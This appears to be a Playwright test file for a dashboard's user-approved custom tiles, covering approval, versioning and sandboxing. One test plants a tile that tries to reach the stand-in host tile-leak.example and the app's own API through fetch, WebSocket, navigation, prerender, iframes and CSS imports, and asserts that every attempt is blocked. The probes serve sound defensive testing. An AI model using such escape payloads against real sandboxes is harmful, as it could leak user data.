import type { APIRequestContext, Page } from '@playwright/test'
import type { AddressInfo } from 'node:net'
import { execFileSync } from 'node:child_process'
import { createServer } from 'node:http'
import process from 'node:process'
import { expect, test } from '@playwright/test'
import { landOnOpsBoard, parkPointerOffNav, sessionTools } from './helpers'
import { APP_BASE_URL, APP_PORT } from './servers'

const headers = { Origin: APP_BASE_URL }
// Nothing is ever paired under "localhost".
const PAIRED_BASE = `http://127.0.0.1:${APP_PORT}`

async function shot(page: Page, name: string) {
  if (process.env.SHOTS)
    await page.screenshot({ path: `${process.env.SHOTS}/${name}.png` })
}

/** The link `kontor open` would open, from the server's own secret. */
function pairingLink(): string {
  const home = `${process.cwd()}/.e2e/dashboard-e2e-${APP_PORT}`
  return execFileSync('bin/kontor', ['open', '--print', '--url', PAIRED_BASE], {
    encoding: 'utf8',
    env: { ...process.env, HOME: `${home}-home`, DASHBOARD_DB_PATH: `${home}.db`, DASHBOARD_PORT: String(APP_PORT) },
  }).trim().split('\n').at(-1)!
}

async function place(request: APIRequestContext, widget: string) {
  const call = await sessionTools(request)
  const { layout } = await call('get_customization', {})
  layout.pages.push({ id: 'mine', title: 'Mine', tiles: [{ widget, col: 1, row: 1, colSpan: 12, rowSpan: 6 }] })
  await call('change_setting', { key: 'workspace.layout', value: layout })
}

// The server is shared with every other spec.
test.afterEach(async ({ request }) => {
  await request.patch('/api/settings/workspace.layout', { headers, data: { value: '' } })
})

test('a tile the session built runs only after the approval, and an earlier version comes back', async ({ page, request }) => {
  const call = await sessionTools(request)
  const html = (word: string) => `<style>
    h2 { margin: 0 0 12px; font-size: 13px } ul { list-style: none; margin: 0; padding: 0 }
    li { display: flex; justify-content: space-between; padding: 6px 0; border-top: 1px solid var(--line) } b { color: var(--brick) }
  </style><script>
    const { html } = kontor
    let more = false
    const draw = data => html\`<h2>${word}</h2><ul>\${[['Projects', data.projects.length], ['<i>Tasks', data.tasks.length], ...(more ? [['More', 1]] : [])].map(([name, n]) => html\`<li>\${name}<b>\${n}</b></li>\`)}</ul><button data-action="more">More</button>\`
    kontor.onData(draw)
    kontor.onAction((action, data) => { more = action === 'more'; return draw(data) })
  </script>`
  const built = await call('build_own_tile', { id: 'overview', title: 'Overview', html: html('First'), reads: ['projects', 'tasks'] })
  await place(request, built.widget)

  await landOnOpsBoard(page)
  await page.addInitScript(() => localStorage.setItem('agent-active-view', 'page:mine'))
  await page.goto(pairingLink())
  await parkPointerOffNav(page)
  const tile = page.getByTestId('own-tile')
  await expect(tile.getByTestId('own-tile-reason')).toContainText('runs once you approve it')
  await expect(tile.locator('iframe')).toHaveCount(0)

  await tile.getByTestId('own-tile-review').click()
  const dialog = page.getByRole('dialog')
  await expect(dialog.getByTestId('own-tile-reads')).toContainText('Your projects')
  await expect(dialog.frameLocator('iframe').locator('li')).toHaveCount(2)
  await expect(dialog.frameLocator('iframe').locator('ul')).toContainText('<i>Tasks')
  await shot(page, 'kachel-pruefen')
  await dialog.getByTestId('own-tile-approve').click()
  const shown = tile.frameLocator('iframe').locator('h2')
  await expect(shown).toHaveText('First')
  await shot(page, 'eigene-seite')
  await tile.frameLocator('iframe').getByRole('button', { name: 'More' }).click()
  await expect(tile.frameLocator('iframe').locator('li')).toHaveCount(3)

  await call('build_own_tile', { id: 'overview', title: 'Overview', html: html('Second'), reads: ['projects', 'tasks'] })
  await expect(tile).toContainText('A new version waits for you.')
  await expect(shown).toHaveText('First')
  await page.getByTestId('toast-action').click()
  await dialog.getByTestId('own-tile-approve').click()
  await expect(shown).toHaveText('Second')

  await page.getByTestId('footer-settings').click()
  await page.getByTestId('settings-nav-own-tiles').click()
  const row = page.getByTestId('own-tile-row').filter({ hasText: 'Overview' })
  await expect(row).toBeVisible()
  await shot(page, 'einstellungen-eigene-kacheln')
  await row.getByTestId('own-tile-open').click()
  await dialog.getByTestId('own-tile-version').click()
  await page.getByRole('option', { name: /approved before/ }).click()
  await dialog.getByTestId('own-tile-approve').click()
  await expect(row).toContainText('Version 1 is shown')
  await row.getByTestId('own-tile-delete').click()
  await row.getByTestId('own-tile-delete-confirm').click()
  await expect(row).toHaveCount(0)
})

test('a tile reaches neither the network nor Kontor, and a start that hung leaves it out', async ({ browser, request }) => {
  const call = await sessionTools(request)
  // Connections are counted at a proxy: page.route misses what the browser opens before it asks the policy.
  const leaks: string[] = []
  const proxy = createServer((req, res) => {
    leaks.push(req.url!)
    res.writeHead(502).end()
  })
  proxy.on('connect', (req, socket) => {
    leaks.push(req.url!)
    socket.on('error', () => {})
    socket.end('HTTP/1.1 502 Bad Gateway\r\n\r\n')
  })
  await new Promise<void>(resolve => proxy.listen(0, '127.0.0.1', resolve))
  const context = await browser.newContext({ proxy: { server: `http://127.0.0.1:${(proxy.address() as AddressInfo).port}`, bypass: '127.0.0.1' } })
  const page = await context.newPage()

  const outside = 'http://tile-leak.example'
  const built = await call('build_own_tile', {
    id: 'escape',
    title: 'Escape',
    html: `<link rel="prerender" href="${outside}/start"><meta http-equiv="refresh" content="0;url=${outside}/meta"><p>start</p><script>
      const tries = {
        page: () => document.title,
        fetch: () => fetch('${outside}/fetch'),
        kontor: () => fetch('${PAIRED_BASE}/api/tasks'),
        script: () => importScripts('${outside}/script'),
        socket: () => new Promise((resolve, reject) => { const s = new WebSocket('ws://tile-leak.example/'); s.onopen = resolve; s.onerror = reject }),
        storage: () => localStorage.length,
        webrtc: () => new RTCPeerConnection(),
        leave: () => { location.href = '${outside}/leave'; if (!location.href.includes('leak')) throw new Error('stays') },
      }
      kontor.onData(async () => {
        const out = []
        for (const [name, run] of Object.entries(tries)) {
          try { await run(); out.push(name + ':open') } catch { out.push(name + ':blocked') }
        }
        return '<p>' + out.join(' ') + '</p>'
          + '<link rel="prerender" href="${outside}/link"><meta http-equiv="refresh" content="0;url=${outside}/meta">'
          + '<iframe src="${outside}/frame"></iframe><iframe srcdoc="<script>location=1</scr' + 'ipt>"></iframe><a href="${outside}/a" ping="${outside}/ping">a</a>'
          + '<img src="${outside}/image" onerror="document.title=1"><svg><image href="${outside}/svg"/><use href="${outside}/use"/></svg>'
          + '<object data="${outside}/object"></object><style>@import "${outside}/import";</style><i style="background:url(${outside}/css)">i</i>'
      })
    </script>`,
  })
  await place(request, built.widget)
  await page.addInitScript(() => localStorage.setItem('agent-active-view', 'page:mine'))
  await page.goto(pairingLink())
  await parkPointerOffNav(page)
  const tile = page.getByTestId('own-tile')
  await tile.getByTestId('own-tile-review').click()
  const drawn = page.getByRole('dialog').frameLocator('iframe')
  await expect(drawn.locator('p')).toHaveText('page:blocked fetch:blocked kontor:blocked script:blocked socket:blocked storage:blocked webrtc:blocked leave:blocked')
  await expect(drawn.locator('link, meta:not([charset]), iframe, a, image, use, object, [src], [onerror]')).toHaveCount(0)
  await page.waitForTimeout(1000)
  expect(leaks.filter(url => url.includes('tile-leak'))).toEqual([])
  await (await context.newPage()).goto(outside).catch(() => {})
  expect(leaks).toContain(`${outside}/`) // the proxy does see what leaves
  expect(page.url()).toContain(PAIRED_BASE)

  await page.getByTestId('own-tile-approve').click()
  await expect(tile.locator('iframe')).toHaveCount(1)
  // What a page leaves behind that hung and was closed.
  await page.addInitScript(() => localStorage.setItem('kontor-own-code-start', '1'))
  await page.goto(PAIRED_BASE)
  await expect(page.getByTestId('safe-start')).toContainText('the last start with them did not finish')
  await expect(tile.getByTestId('own-tile-reason')).toContainText('started without your own tiles')
  await expect(tile.locator('iframe')).toHaveCount(0)
  await shot(page, 'sicherer-start')
  await context.close()
  proxy.close()
})
